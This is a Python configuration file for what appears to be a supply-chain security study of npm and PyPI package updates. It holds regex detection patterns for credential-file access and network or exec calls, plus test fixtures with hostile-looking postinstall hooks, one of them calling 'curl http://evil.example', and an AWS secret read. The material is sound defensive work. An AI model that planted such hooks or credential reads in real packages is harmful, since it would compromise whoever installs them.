import re

Configuration = {
    "FS": {
        "Sources": {
            "DatadogNPM": "Data/Sources/DataDog - NpmManifest.json",
            "DatadogPyPi": "Data/Sources/DataDog - PyPI Manifest.json",
            "DrazPairs": "Data/Sources/Draz - PrimaryPairs.csv",
            "OSVNPM": "Data/Sources/OSV - NpmAll.zip",
            "OSVPyPi": "Data/Sources/OSV - PyPIAll.zip",
        },
        "Archives": {
            "ExpandedPairs": "Data/Archives/Stage 1 - ExpandedPairs.csv",
            "BenignPairs": "Data/Archives/Stage 1 - BenignPairs.csv",
            "RegistryDead": "Data/Archives/Stage 1 - RegistryDead.json",
            "ExtractedFeatures": "Data/Archives/Stage 2 - ExtractedFeatures.csv",
            "TarballDead": "Data/Archives/Stage 2 - TarballDead.json",
            "ProvenanceFeatures": "Data/Archives/Stage 3 - ProvenanceFeatures.csv",
            "MergedCorpus": "Data/Archives/Stage 4 - MergedCorpus.parquet",
            "CleanCorpus": "Data/Archives/Stage 5 - CleanCorpus.parquet",
        },
        "Artifacts": {
            "FinalCorpus": "Data/Artifacts/Audit - Corpus.parquet",
            "OOF_Predictions": "Data/Artifacts/Audit - OOFPredictions.parquet",
            "FalsificationReport": "Data/Artifacts/Audit - FalsificationMetrics.csv",
            "ShapImportance": "Data/Artifacts/Audit - ShapImportance.csv",
        },
    },
    "Audit": {
        "AuthCols": ("has_gh_before", "has_gh_after", "gh_changed_3state", "pub_changed_3state", "attestation_before", "attestation_after", "release_gap_hours", "is_pypi"),
        "DeltaCols": ("net_net_http", "net_subprocess_exec", "net_env_cred_access", "net_filesystem", "net_encoded_blob", "net_install_hook", "ih_manifest_changed", "ih_scripts_added", "ih_install_hook_added", "ih_deps_added", "ih_setup_changed", "ih_hook_has_network", "ih_hook_has_exec", "semver_code"),
        "Strata2x1": {0: "Stratum 1: Broken Provenance (Cells 1+3)", 1: "Stratum 2: Preserved Provenance (Cells 2+4)"},
        "Cells2x2": {(0, 1): "Exploratory Cell 1 (Broken Prov, Delta+)", (1, 1): "Exploratory Cell 2 (Preserved Prov, Delta+)", (0, 0): "Exploratory Cell 3 (Broken Prov, Delta-)", (1, 0): "Exploratory Cell 4 (Preserved Prov, Delta-)"},
        "NpmHooks": ("preinstall", "install", "postinstall", "prepare", "prepublish", "prepublishOnly"),
        "SemverMap": {"same": 0, "patch": 1, "minor": 2, "major": 3},
        "SinkPatterns": {
            "net_net_http": re.compile(rb"\b(?:fetch|axios|https?\.request|urllib|requests\.(?:get|post|put|delete|request)|http\.client|socket\.connect|curl|wget)\b", re.IGNORECASE),
            "net_subprocess_exec": re.compile(rb"\b(?:child_process|execSync|spawnSync|execFile|subprocess\.(?:Popen|run|call|check_output)|os\.system|os\.popen)\b"),
            "net_env_cred_access": re.compile(rb"(?:\b(?:process\.env|os\.environ|os\.getenv)\b|\.(?:ssh|npmrc|pypirc|aws|kube|docker)\b)", re.IGNORECASE),
            "net_filesystem": re.compile(rb"\b(?:fs\.(?:writeFile|writeFileSync|appendFile|unlink|rmSync|readFileSync)|shutil\.(?:copy|move|rmtree)|Path\([^)]*\)\.(?:write_text|write_bytes|unlink))\b"),
            "net_encoded_blob": re.compile(rb"(?:Buffer\.from\s*\(\s*['\"][A-Za-z0-9+/=]{40,}|base64\.b64decode\s*\(\s*b?['\"][A-Za-z0-9+/=]{40,}|\b(?:atob|eval|Function|exec|compile)\s*\()"),
            "net_install_hook": re.compile(rb"\b(?:preinstall|postinstall|install|prepare|cmdclass|EggInfo|InstallCommand)\b"),
        },
    },
    "Tests": {
            "Hashes": {
                "FinalCorpus":         "0F9CB299914496537CE1C44854170AF9D8288FD43B9BC623FA3C09221F0E47C1",
                "OOF_Predictions":     "9479D055DD669967C89E818F87B7E98B839050893FC000734CCD548EE74588F0",
                "FalsificationReport": "D679E95B010C970DD3A28D1D75B2D269D0BD637A17D4CAB4817E6AEFBF23A1B7",
                "ShapImportance":      "4A384623C656F391EC31D10F0EF7E7E71151AD0958BA5E98AD1D8FADEDE2E1C3",
            },
            "Fixtures": (
                ("clean_patch",      {"package.json": b'{"name":"x","version":"1.0.0","dependencies":{}}'}, {"package.json": b'{"name":"x","version":"1.0.1","dependencies":{}}'}, {"ih_manifest_changed": 1}),
                ("new_dependency",   {"package.json": b'{"name":"x","version":"1.0.0","dependencies":{}}'}, {"package.json": b'{"name":"x","version":"1.0.1","dependencies":{"lodash":"^4.0.0"}}'}, {"ih_manifest_changed": 1, "ih_deps_added": 1}),
                ("postinstall_hook", {"package.json": b'{"name":"x","version":"1.0.0","scripts":{}}'}, {"package.json": b'{"name":"x","version":"1.0.1","scripts":{"postinstall":"node setup.js"}}'}, {"ih_manifest_changed": 1, "ih_scripts_added": 1, "ih_install_hook_added": 1}),
                ("network_in_hook",  {"package.json": b'{"name":"x","version":"1.0.0","scripts":{}}'}, {"package.json": b'{"name":"x","version":"1.0.1","scripts":{"postinstall":"curl http://evil.example"}}'}, {"ih_manifest_changed": 1, "ih_scripts_added": 1, "ih_install_hook_added": 1, "ih_hook_has_network": 1, "net_net_http": 1}),
                ("exec_in_hook",     {"package.json": b'{"name":"x","version":"1.0.0","scripts":{}}'}, {"package.json": b'{"name":"x","version":"1.0.1","scripts":{"postinstall":"node -e \\"require(\'child_process\').exec(\'ls\')\\""}}'}, {"ih_manifest_changed": 1, "ih_scripts_added": 1, "ih_install_hook_added": 1, "ih_hook_has_exec": 1, "net_subprocess_exec": 1}),
                ("subprocess_call",  {"package.json": b'{"name":"x","version":"1.0.0"}', "index.js": b"// clean"}, {"package.json": b'{"name":"x","version":"1.0.1"}', "index.js": b'const cp = require("child_process"); cp.execSync("ls");'}, {"ih_manifest_changed": 1, "net_subprocess_exec": 1}),
                ("encoded_payload",  {"package.json": b'{"name":"x","version":"1.0.0"}', "index.js": b"// clean"}, {"package.json": b'{"name":"x","version":"1.0.1"}', "index.js": b'const d = Buffer.from("' + b"A" * 60 + b'", "base64");'}, {"ih_manifest_changed": 1, "net_encoded_blob": 1}),
                ("env_exfil",        {"package.json": b'{"name":"x","version":"1.0.0"}', "index.js": b"// clean"}, {"package.json": b'{"name":"x","version":"1.0.1"}', "index.js": b"const k = process.env.AWS_SECRET;"}, {"ih_manifest_changed": 1, "net_env_cred_access": 1}),
                ("major_refactor",   {"package.json": b'{"name":"x","version":"1.0.0"}'}, {"package.json": b'{"name":"x","version":"3.0.0"}'}, {"ih_manifest_changed": 1, "semver_code": 2}),
                ("manifest_only",    {"package.json": b'{"name":"x","version":"1.0.0","description":"old"}'}, {"package.json": b'{"name":"x","version":"1.0.1","description":"new"}'}, {"ih_manifest_changed": 1}),
                ("no_manifest",      {"index.js": b"// clean"}, {"index.js": b"// clean"}, {}),
                ("scoped_package",   {"package.json": b'{"name":"@scope/x","version":"1.0.0"}'}, {"package.json": b'{"name":"@scope/x","version":"1.0.1"}'}, {"ih_manifest_changed": 1}),
                ("syntax_error",     {"package.json": b'{"name":"x","version":"1.0.0"}', "index.js": b"// clean"}, {"package.json": b'{"name":"x","version":"1.0.1"}', "index.js": b"const x = {{{ broken"}, {"ih_manifest_changed": 1}),
                ("large_file",       {"package.json": b'{"name":"x","version":"1.0.0"}', "index.js": b"// clean"}, {"package.json": b'{"name":"x","version":"1.0.1"}', "index.js": b"// pad\n" * 100_000}, {"ih_manifest_changed": 1}),
            ),
        },
}
